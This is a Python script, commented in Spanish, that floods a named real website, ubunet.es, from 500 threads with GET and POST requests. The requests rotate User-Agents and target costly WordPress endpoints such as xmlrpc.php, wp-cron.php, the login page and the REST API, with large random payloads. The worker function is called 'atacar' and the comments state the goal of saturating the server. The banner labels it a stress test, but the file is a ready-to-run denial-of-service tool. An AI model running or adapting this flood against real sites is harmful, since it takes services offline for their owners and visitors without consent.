import threading
import requests
import time
import random
import string

TARGET_URL = "https://ubunet.es/"
NUM_THREADS = 500

# Contador global thread-safe
counter_lock = threading.Lock()
request_count = 0
error_count = 0
stop_event = threading.Event()

# ─── Payload pesado para saturar más ──────────────────────────────────────────

def random_string(length=1024):
    """Genera una cadena aleatoria para usar como payload."""
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

# Headers pesados que obligan al servidor a procesar más
HEAVY_HEADERS = {
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': 'es-ES,es;q=0.9,en-US;q=0.8,en;q=0.7,fr;q=0.6,de;q=0.5,it;q=0.4',
    'Accept-Encoding': 'gzip, deflate, br',
    'Cache-Control': 'no-cache',
    'Pragma': 'no-cache',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
}

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Safari/604.1',
]

# Rutas pesadas que obligan al servidor a trabajar más
HEAVY_PATHS = [
    '',                              # página principal
    '?s=' + random_string(200),      # búsqueda con query larga
    '?p=1&preview=true',             # preview de posts
    'wp-login.php',                  # página de login
    'xmlrpc.php',                    # endpoint XML-RPC (pesado)
    'wp-cron.php',                   # cron (dispara tareas)
    'feed/',                         # RSS feed (genera XML)
    '?feed=rss2',                    # RSS alternativo
    'wp-json/wp/v2/posts',           # API REST (genera JSON)
    'wp-json/wp/v2/pages',           # API REST páginas
    'wp-json/wp/v2/users',           # API REST usuarios
    'wp-admin/',                     # panel admin
    'sitemap.xml',                   # sitemap (genera XML completo)
]

def atacar():
    global request_count, error_count
    session = requests.Session()
    session.headers.update(HEAVY_HEADERS)

    while not stop_event.is_set():
        try:
            # Rotar User-Agent y elegir ruta aleatoria
            session.headers['User-Agent'] = random.choice(USER_AGENTS)
            path = random.choice(HEAVY_PATHS)
            url = TARGET_URL.rstrip('/') + '/' + path

            # Alternar entre GET y POST para más carga
            if random.random() < 0.3:
                # POST con payload pesado (30% de las veces)
                payload = {
                    'log': random_string(64),
                    'pwd': random_string(128),
                    'data': random_string(2048),
                }
                response = session.post(url, data=payload, timeout=15)
            else:
                # GET normal (70%)
                response = session.get(url, timeout=15)

            with counter_lock:
                request_count += 1
                count = request_count

            status = response.status_code
            size_kb = len(response.content) / 1024
            print(f"[{count}] → {path or '/'} | Estado: {status} | {size_kb:.1f} KB")

        except requests.exceptions.RequestException as e:
            with counter_lock:
                error_count += 1
            short_err = str(e)[:80]
            print(f"ERROR: {short_err}")

threads = []

print(f"\n{'='*55}")
print(f"  STRESS TEST HEAVY - Peticiones pesadas")
print(f"  Objetivo: {TARGET_URL}")
print(f"  Hilos: {NUM_THREADS}")
print(f"  Modo: GET + POST con payloads pesados")
print(f"{'='*55}\n")

for i in range(NUM_THREADS):
    t = threading.Thread(target=atacar)
    t.daemon = True
    threads.append(t)
    t.start()

try:
    while True:
        time.sleep(1)
        with counter_lock:
            print(f"\n--- ⚡ Peticiones: {request_count} | Errores: {error_count} | Hilos activos: {threading.active_count()-1} ---")
except KeyboardInterrupt:
    print("\n\nDeteniendo hilos...")
    stop_event.set()
    time.sleep(1)
    with counter_lock:
        total = request_count
        errors = error_count
    print(f"\n{'='*55}")
    print(f"  RESULTADOS FINALES")
    print(f"  Total peticiones: {total}")
    print(f"  Total errores:    {errors}")
    print(f"  Tasa de éxito:    {((total-errors)/total*100) if total else 0:.1f}%")
    print(f"{'='*55}\n")
